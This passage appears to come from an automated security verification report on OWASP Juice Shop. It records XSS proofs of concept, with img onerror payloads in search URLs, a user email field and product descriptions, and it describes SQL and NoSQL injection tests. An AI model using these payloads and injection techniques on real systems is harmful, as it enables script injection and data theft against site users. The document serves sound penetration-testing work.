Application browser capture; highlights and captions added by the Verifier. Illustrates recorded step 1. View as anonymous. Dialog drawn from the recorded execution event.
```

```text
Test agent's explanation: Screenshot shows the alert dialog with the marker value triggered from the search page.
```


##### Evidence images

![Evidence image evidence/T-035-dom-xss-from-search-query-trusted-as-html-http-3.png](evidence/T-035-dom-xss-from-search-query-trusted-as-html-http-3.png)

![Evidence image evidence/T-035-dom-xss-from-search-query-trusted-as-html-explanation-2.png](evidence/T-035-dom-xss-from-search-query-trusted-as-html-explanation-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-035-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the second entry of step 1.

```text
Test agent's account: Finding claims that loading /#/search with q=<img src=x onerror=alert(marker)> causes the Angular search component to insert the query into innerHTML unsanitized, executing attacker JavaScript (DOM XSS) in the victim's browser.
```

**Attack · step 1** · `GET /#/search?q=<img src=x onerror=alert('vrf5b758d3c'.concat('46fe9995'))>` as anonymous → 200, 9984 bytes, marker executed, 42 requests

```text
Test agent: Browser navigated to /#/search?q=<payload> (fragment, never sent to server)
Verifier's observation: marker executed
```

```http
GET / HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=UTF-8
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — No HTTP request was recorded for this test.
- **Result** — The injected script ran in the browser.
- **Verdict** — 🔴 **Verified.**

Cross-run key `frontend/src/app/search-result/search-result.component.ts|CWE-79` · files: `evidence/T-035-dom-xss-from-search-query-trusted-as-html.json`, `evidence/T-035-dom-xss-from-search-query-trusted-as-html.png`, `evidence/T-035-poc.har`, `evidence/T-035-dom-xss-from-search-query-trusted-as-html-http-3.png`, `evidence/T-035-dom-xss-from-search-query-trusted-as-html-explanation-2.png` · [test details](#details-t-035)

<a id="t-006"></a>
#### 🟥 T-006 · Angular Sanitizer Bypass DOM XSS

**Verified** · confidence high · **🟡 Medium → 🟠 High**

**What the test showed:** The injected script ran in the browser.

**Limits:** 1 of 2 variants tested. Result based on variant variant-002. Only the cited requests are covered.

[test details](#details-t-006)

##### 🟥 Variant variant-002

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, high confidence | **🟡 Medium → 🟠 High** | CWE-79 · XSS | not-reviewed | 2026-12-22 16:57 UTC | [F-006](../assessment/appsec-assessment-juice-shop-standard.html#t-006) |

**What the test showed:** Cross-site scripting, because a script sent in the request ran in the browser.

- ✓ **Why this proves it:** The browser showed a dialog with the Verifier's random marker. Only a script that ran can produce it; a payload that is merely reflected in the answer does not count.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only
- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity Medium → High.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **1** | `browser GET /#/search?q=<img src=x onerror=alert('vrf87d4c7b7'.concat('516769d1'))>` | anonymous | 200, 9984 bytes, marker executed, 42 requests |

##### Exploit in the application

![Application screenshot evidence/T-006-012c172dc2bf20e7-angular-sanitizer-bypass-dom-xss.png](evidence/T-006-012c172dc2bf20e7-angular-sanitizer-bypass-dom-xss.png)

```text
Application browser capture; highlights and captions added by the Verifier. Illustrates recorded step 1. View as anonymous. Dialog drawn from the recorded execution event.
```

```text
Test agent's explanation: Screenshot shows the alert dialog with the marker value triggered on the search page.
```


##### Evidence images

![Evidence image evidence/T-006-012c172dc2bf20e7-angular-sanitizer-bypass-dom-xss-http-1.png](evidence/T-006-012c172dc2bf20e7-angular-sanitizer-bypass-dom-xss-http-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-006-012c172dc2bf20e7-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: An attacker crafts a URL with q=<img src=x onerror=alert(...)> ; when a visitor opens /#/search with that query, the payload executes in their browser session, proving the sanitizer-bypass DOM XSS.
```

**Attack · step 1** · `GET /#/search?q=<img src=x onerror=alert('vrf87d4c7b7'.concat('516769d1'))>` as anonymous → 200, 9984 bytes, marker executed, 42 requests

```text
Test agent: Navigated to the search page with an HTML payload in the q parameter
Verifier's observation: marker executed
⟦<!doctype html>⟧: Page loaded and rendered the SPA where the payload executed
```

```http
GET / HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=UTF-8

⟦<!doctype html>⟧
<html lang="en" data-beasties-container>
<head>
  <meta charset="utf-8">
  <title>OWASP Juice Shop</title>
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — No HTTP request was recorded for this test.
- **Result** — The injected script ran in the browser.
- **Verdict** — 🔴 **Verified.**

Cross-run key `frontend/src/app/about/about.component.ts|CWE-79` · files: `evidence/T-006-012c172dc2bf20e7-angular-sanitizer-bypass-dom-xss.json`, `evidence/T-006-012c172dc2bf20e7-angular-sanitizer-bypass-dom-xss.png`, `evidence/T-006-012c172dc2bf20e7-poc.har`, `evidence/T-006-012c172dc2bf20e7-angular-sanitizer-bypass-dom-xss-http-1.png`

##### ▫ Variant variant-001

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | **🟡 Medium → 🟠 High** | CWE-79 · XSS | [F-006](../assessment/appsec-assessment-juice-shop-standard.html#t-006) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-002.

- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity Medium → High.

Cross-run key `frontend/src/app/about/about.component.ts|CWE-79`

<a id="t-032"></a>
#### 🟨 T-032 · Stored XSS in feedback gallery on About page — about.component.ts:120

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, confidence unavailable | 🟠 High, unchanged | CWE-79 · XSS | not-reviewed | 2026-12-22 16:59 UTC | [F-032](../assessment/appsec-assessment-juice-shop-standard.html#t-032) |

**Why not confirmed:** Agent stuck: the Verifier refused its steps repeatedly, the last an incomplete test plan or step. A new run may get further.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `GET /rest/captcha` | anonymous | 200, 47 bytes |
| 4 | `POST /api/Feedbacks` | anonymous | 201, 152 bytes |
| 5 | `browser GET /#/about` | anonymous | 200, 9984 bytes, marker not executed, 30 requests |
| 6 | `GET /api/Feedbacks/9` | anonymous | 401, 972 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 3 HTTP responses.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent stuck: the Verifier refused its steps repeatedly, the last an incomplete test plan or step.

Cross-run key `frontend/src/app/about/about.component.ts|CWE-79` · files: `evidence/T-032-poc.har`, `evidence/T-032-stored-xss-in-feedback-gallery-on-about-page-http-1.png` · [test details](#details-t-032)

<a id="t-033"></a>
#### 🟨 T-033 · Stored XSS in administration user — administration.component.ts:92

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-79 · XSS | clear | 2026-12-22 17:01 UTC | [F-033](../assessment/appsec-assessment-juice-shop-standard.html#t-033) |

**Why not confirmed:** Agent's assessment: The POST /api/Users write stored a payload containing an onerror-based script (`&lt;img src=x onerror=alert('vrf200b013f'.concat('b560d2fa'))&gt;@test.com`) in the email field of a newly created user, as confirmed by the 201 response reflecting ….

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **5** | `POST /api/Users` | anonymous | 201, 359 bytes |
| 6 | `browser GET /#/administration` | admin-1 | 200, 9984 bytes, marker not executed, 26 requests |
| 7 | `browser GET /#/administration` | admin-1 | 200, 9984 bytes, marker not executed, 26 requests |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-033-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: Attacker registered a user whose email contained an XSS payload with marker vrf200b013f, and the server stored it verbatim. This shows the stored-XSS input vector works, but browser verification of the admin page did not observe the payload executing, so exploitation is not proven.
```

**Attack · step 5** · `POST /api/Users` as anonymous → 201, 359 bytes

```text
Test agent: Register a user with an HTML/script payload as the email address
⟦<img src=x onerror=alert('vrf200b013f'.concat('b560d2fa'))>@test.com⟧: Stored payload returned verbatim by the API
```

```http
POST /api/Users HTTP/1.1

{"email":"<img src=x onerror=alert('vrf200b013f'.concat('b560d2fa'))>@test.com","password":"Test1234!","passwordRepeat":"Test1234!"}

HTTP/1.1 201 Created
location: /api/Users/26
content-type: application/json; charset=utf-8

"email":"⟦<img src=x onerror=alert('vrf200b013f'.concat('b560d2fa'))>@test.com⟧"
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 1 HTTP response.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: The POST /api/Users write stored a payload containing an onerror-based script (`&lt;img src=x onerror=alert('vrf200b013f'.concat('b560d2fa'))&gt;@test.com`) in the email field of a newly created user, as confirmed by the 201 ….

Cross-run key `frontend/src/app/administration/administration.component.ts|CWE-79` · files: `evidence/T-033-poc.har`, `evidence/T-033-stored-xss-in-administration-user-http-1.png` · [test details](#details-t-033)

<a id="t-034"></a>
#### 🟨 T-034 · Stored XSS in product descriptions — search-result.component.ts:113

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-79 · XSS | clear | 2026-12-22 17:04 UTC | [F-034](../assessment/appsec-assessment-juice-shop-standard.html#t-034) |

**Why not confirmed:** Agent's assessment: A product was created via POST /api/Products with an onerror-based payload containing the required marker expression, and GET /rest/products/search confirms the raw unsanitized description is stored and returned verbatim (steps 6,9), consi….

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **6** | `POST /api/Products` | account-1 | 201, 303 bytes |
| 7 | `browser GET /#/search?q=vrf2af62d4b-test` | anonymous | 200, 9984 bytes, marker not executed, 41 requests |
| 8 | `browser GET /#/search?q=vrf2af62d4b-test` | anonymous | 200, 9984 bytes, marker not executed, 41 requests |
| **9** | `GET /rest/products/search?q=vrf2af62d4b` | anonymous | 200, 317 bytes |
| 10 | `browser GET /#/search?q=vrf2af62d4b` | anonymous | 200, 9984 bytes, marker not executed, 41 requests |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-034-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 6, which is not an exact quote from its recorded answer; the outcome role of step 9, since the verdict is inconclusive; shown as an attack; the excerpt of step 9, which is not an exact quote from its recorded answer; mark 1, which is not in the URL-decoded request of step 6; mark 2, which is not in the answer shown of step 9.

```text
Test agent's account: An attacker creates a product with a malicious description via POST /api/Products; the description is stored unsanitized and later returned by the product search endpoint, which the frontend renders via innerHTML after bypassing Angular sanitization, allowing arbitrary script execution for any shopper viewing the product.
```

**Attack · step 6** · `POST /api/Products` as account-1 → 201, 303 bytes

```text
Test agent: Attacker creates a product with an XSS payload in its description
```

```http
POST /api/Products HTTP/1.1

{"name":"vrf2af62d4b-test","description":"<img src=x onerror=\"alert('vrf2af62d4b'.concat('4f3df3bc'))\">","price":1}

HTTP/1.1 201 Created
location: /api/Products/57
content-type: application/json; charset=utf-8
```

**Attack · step 9** · `GET /rest/products/search?q=vrf2af62d4b` as anonymous → 200, 317 bytes

```text
Test agent: Stored payload is returned verbatim by the product search API that feeds the vulnerable component
```

```http
GET /rest/products/search?q=vrf2af62d4b HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 2 HTTP responses.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: A product was created via POST /api/Products with an onerror-based payload containing the required marker expression, and GET /rest/products/search confirms the raw unsanitized description is stored and returned verbati….

Cross-run key `frontend/src/app/search-result/search-result.component.ts|CWE-79` · files: `evidence/T-034-poc.har`, `evidence/T-034-stored-xss-in-product-descriptions-http-1.png` · [test details](#details-t-034)

<a id="t-078"></a>
#### 🟨 T-078 · Stored unsanitized client IP header value — routes/saveLoginIp.ts:32

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-79 · XSS | needs-attention | 2026-12-22 17:08 UTC | [F-078](../assessment/appsec-assessment-juice-shop-standard.html#t-078) |

**Why not confirmed:** Agent's assessment: The finding requires setting a custom 'true-client-ip' request header to inject the stored XSS payload via saveLoginIp.ts.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 5 | `GET /rest/saveLoginIp` | account-1 | 200, 341 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 1 HTTP response.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: The finding requires setting a custom 'true-client-ip' request header to inject the stored XSS payload via saveLoginIp.ts.

Cross-run key `routes/saveloginip.ts|CWE-79` · files: `evidence/T-078-poc.har`, `evidence/T-078-stored-unsanitized-client-ip-header-value-http-1.png` · [test details](#details-t-078)

<a id="t-080"></a>
#### 🟨 T-080 · DOM XSS — data-export.component.ts:72

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-79 · XSS | needs-attention | 2026-12-22 17:10 UTC | [F-080](../assessment/appsec-assessment-juice-shop-standard.html#t-080) |

**Why not confirmed:** Agent's assessment: The finding describes document.write(userData) in data-export.component.ts without sanitization, which is a real sink.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — No HTTP response was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: The finding describes document.write(userData) in data-export.component.ts without sanitization, which is a real sink.

Cross-run key `frontend/src/app/data-export/data-export.component.ts|CWE-79` · [test details](#details-t-080)

<a id="t-081"></a>
#### 🟨 T-081 · DOM XSS from last login IP in token — last-login-ip.component.ts:40

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-79 · XSS | needs-attention | 2026-12-22 17:12 UTC | [F-081](../assessment/appsec-assessment-juice-shop-standard.html#t-081) |

**Why not confirmed:** Agent's assessment: The sink at last-login-ip.component.ts:40 uses bypassSecurityTrustHtml on payload.data.lastLoginIp from the JWT, which would execute HTML if present.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: The sink at last-login-ip.component.ts:40 uses bypassSecurityTrustHtml on payload.data.lastLoginIp from the JWT, which would execute HTML if present.

Cross-run key `frontend/src/app/last-login-ip/last-login-ip.component.ts|CWE-79` · [test details](#details-t-081)

<a id="t-082"></a>
#### 🟨 T-082 · DOM XSS from order ID in track result — track-result.component.ts:49

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, confidence unavailable | 🟡 Medium, unchanged | CWE-79 · XSS | not-reviewed | 2026-12-22 17:13 UTC | [F-082](../assessment/appsec-assessment-juice-shop-standard.html#t-082) |

**Why not confirmed:** Limit reached: the run's time limit; raise it with --max-duration.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Limit reached: the run's time limit; raise it with --max-duration.

Cross-run key `frontend/src/app/track-result/track-result.component.ts|CWE-79` · [test details](#details-t-082)

## Appendix: test details

The test agent's plan and own words and the evidence review, per finding. They are not proof: a verdict rests only on the steps the Verifier checked.

<a id="details-t-010"></a>
<details>
<summary>T-010: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/products/search
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 16
  path: /rest/products/search
  hypothesis: The q parameter is concatenated unsanitized into a SQL LIKE clause; injecting a quote and boolean
    predicate changes the returned product set.
- step: 20
  path: /rest/products/search
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
```

**Other observations** (not verified)

```text
Concluded by the Verifier: confirmed from steps 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14; the test ended without a verdict from the test agent (stopped: action repetition allowance exhausted; no further execution).
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

Clear after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-010-e6c265dd665bf725-sql-injection-in-product-search-query-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-011"></a>
<details>
<summary>T-011: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /rest/products/search
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 17
  path: /rest/products/search
  hypothesis: The q parameter is concatenated unsanitized into a SQL LIKE clause in routes/search.ts, allowing UNION
    SELECT injection to read arbitrary data via a marker constant.
- step: 21
  path: /rest/products/search
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
```

**Other observations** (not verified)

```text
Concluded by the Verifier: confirmed from steps 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15; the test ended without a verdict from the test agent (stopped: action repetition allowance exhausted; no further execution).
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

Clear after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-011-sql-injection-in-product-search-query-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-009"></a>
<details>
<summary>T-009 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/user/login
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
```

**Test agent's explanation** (not proof)

```text
The control-character probe on the login email field showed a stable, reproducible split: unescaped single-quote breaks caused a backend SQL engine error (500) while the balanced counterpart (escaped quote) returned the normal 401 unauthorized, confirming that the submitted email value is interpolated unsanitized into the SQL query at routes/login.ts:34. This behavioral difference (syntax-breaking character causing an engine error, its balanced counterpart not) is direct proof of SQL injection in the login query as described in the finding, run twice for reproducibility.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

</details>
<details>
<summary>T-009 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>
<details>
<summary>T-009 · variant variant-003: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>
<details>
<summary>T-009: evidence review</summary>

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: time.
```

</details>

<a id="details-t-041"></a>
<details>
<summary>T-041: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/products/{id}/reviews
  hypothesis: The id path param is concatenated unsanitized into a $where JS predicate; true predicates return the
    reviews array populated while false predicates return it empty, compared against a stable numeric baseline.
- step: 6
  path: /rest/products/{id}/reviews
  hypothesis: The id path param is concatenated unsanitized into a $where JS predicate; true predicates return the
    reviews array populated while false predicates return it empty, compared against a stable numeric baseline.
- step: 10
  path: /rest/products/{id}/reviews
  hypothesis: The id path param is concatenated unsanitized into a $where JS predicate without surrounding quotes;
    true predicates return the reviews array populated while false predicates return it empty, compared against
    a stable numeric baseline.
```

**Test agent's explanation** (not proof)

```text
The :id path parameter is concatenated unsanitized into a $where JS predicate. Injecting '1 && (true-predicate)' consistently returned populated reviews (length 395) matching baseline, while '1 && (false-predicate)' consistently returned an empty result (length 30), across two repeated control pairs, demonstrating boolean-based NoSQL injection in the reviews lookup.
```

**Other observations** (not verified)

```text
Earlier quoted template variants caused 500 SyntaxError, indicating no surrounding quotes around the id value in the $where expression, consistent with source at showProductReviews.ts:31/36.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-041-4b2b7fd4636e3f3f-nosql-injection-in-product-review-lookup-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-043"></a>
<details>
<summary>T-043 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/track-order/:id
  hypothesis: The id parameter is injected unescaped into a $where JS predicate; a quote-breaking predicate changes
    which orders are returned.
- step: 17
  path: /rest/track-order/:id
  hypothesis: Using a real orderId as baseline, injecting a true/false predicate after breaking out of the quoted
    string should toggle whether that record is returned.
```

**Test agent's explanation** (not proof)

```text
The track-order id parameter is injected unescaped into a MongoDB $where JS predicate. Using a real orderId as baseline, appending a quote-breaking true/false predicate toggled whether the matching order's totalPrice field was returned: true-predicate controls consistently returned the record (length 351, totalPrice present) while false-predicate controls consistently returned the empty/not-found placeholder (length 98), across two repeated rounds. This confirms the $where injection alters query logic.
```

**Other observations** (not verified)

```text
Baseline orderId came from admin-1 order-history; account-1 had no orders to use as baseline.
Prerequisite read: GET /rest/order-history, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

</details>
<details>
<summary>T-043 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>
<details>
<summary>T-043 · variant variant-003: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>
<details>
<summary>T-043: evidence review</summary>

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: time.
```

</details>

<a id="details-t-044"></a>
<details>
<summary>T-044 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /rest/products/reviews
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
```

**Test agent's explanation** (not proof)

```text
The route PATCH /rest/products/reviews passes req.body.id unvalidated into the MongoDB _id filter with multi:true. The Verifier's control-character probe on the id field demonstrated a true syntax-breaking $regex injection causing a backend engine error (steps 5 and 7), while the balanced counterpart with identical structure but no unterminated operator syntax returned normal 200 responses (steps 6 and 8). This confirms attacker-controlled operator syntax reaches the MongoDB query engine unsanitized at the _id filter, matching the finding's described sink (routes/updateProductReviews.ts:18) and proving the NoSQL operator injection primitive.
```

**Other observations** (not verified)

```text
The underlying business-logic impact (updating other users' reviews via an operator like $ne) follows directly from the confirmed injection primitive and the multi:true/no-ownership-check code path seen in source, but was not separately re-exercised since the engine-error control pair already proves the injection.
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

</details>
<details>
<summary>T-044 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>
<details>
<summary>T-044: evidence review</summary>

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: time.
```

</details>

<a id="details-t-040"></a>
<details>
<summary>T-040: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /rest/products/{id}/reviews
  hypothesis: The id path parameter is spliced unsanitized into a MongoDB $where JS predicate, allowing boolean
    injection via the product reviews route when the noSqlCommandChallenge path is active.
- step: 7
  path: /rest/products/{id}/reviews
  hypothesis: The id path parameter is spliced unsanitized into a MongoDB $where JS predicate as a bare numeric
    expression (no quoting), allowing boolean injection.
```

**Test agent's explanation** (not proof)

```text
The id path parameter is concatenated unsanitized into a MongoDB $where JS predicate at showProductReviews.ts:36. Boolean injection controls with true/false predicates produced a stable split: true predicates returned the full reviews list (length 395), false predicates returned an empty-array response (length 30), reproduced twice across two independent predicate pairs, confirming server-side JS execution of attacker-controlled input.
```

**Other observations** (not verified)

```text
Derived request: GET /rest/products/:id/reviews, resolved from the source before the test. Reason: server.ts:670 registers it for a handler of routes/showProductReviews.ts
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-040-input-in-executable-nosql-predicate-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-042"></a>
<details>
<summary>T-042: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /rest/track-order/:id
  hypothesis: The id param is spliced unescaped into a MongoDB $where predicate; a true predicate matches all documents
    while a false predicate matches none, producing distinct orderId results.
- step: 16
  path: /rest/track-order/:id
  hypothesis: The id value is spliced into a server-side $where JS predicate; injecting a busy-wait loop delays
    the response while the baseline returns immediately, proving code execution in the predicate.
- step: 22
  path: /rest/track-order/:id
  hypothesis: The id value is spliced into a server-side $where JS predicate; a recursive busy-wait expression (no
    semicolons, to avoid path-encoding ambiguity) delays the response while the baseline returns immediately, proving
    code execution in the predicate.
- step: 27
  path: /rest/track-order/:id
  hypothesis: The id path param is spliced unescaped into a MongoDB $where JS predicate; a true predicate matches
    every document (returning multiple orders) while a false predicate matches none, proving server-side JS evaluation
    of attacker input.
```

**Other observations** (not verified)

```text
Experiment without proof: the complementary true predicates did not produce the same observation
Derived request: GET /rest/track-order/:id, resolved from the source before the test. Reason: server.ts:654 registers it for a handler of routes/trackOrder.ts
```

#### Technical QA

needs-attention. 1 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Questions returned to the test agent within the existing limits.
QA interpretation from review 1. Step 2 (observed). Injecting an unescaped single quote into the id path parameter caused a 500 SyntaxError, indicating the value is spliced into server-executed JS rather than merely reflected.
QA interpretation from review 1. Step 5 (open). Boolean true/false predicate pairs (steps 4-13) returned identical reflected-id responses because the test orderId never matches any real document, leaving the true/false behavioral split unconfirmed.
QA interpretation from review 1. Step 18 (open). The timing-based proof attempt was refused by the request layer due to path encoding ambiguity, so code-execution timing confirmation was not completed.

All boolean-predicate controls were tested against an orderId matching no document. Since the fallback `result.data[0] = { orderId: id }` only fires on zero matches, a true predicate and a false predicate look identical whenever no real order matches, masking any genuine behavioral difference. The test never tried a real/existing orderId (e.g. via an authenticated order) so a true predicate could actually match a stored document and differ from a false predicate.
Follow-up question: Can you identify or create an order with a known orderId (via authenticated checkout or seed data) and re-run the boolean predicate pair against that real orderId, so a true-predicate match can be distinguished from a false-predicate non-match?

Step 2's unescaped quote produced a 500 SyntaxError, a strong signal that the id value is spliced unmodified into server-executed JS rather than merely reflected back. The proposed rationale treats this as only 'consistent with' injection, without weighing it as a distinguishing data point against the counter-hypothesis of pure reflection.
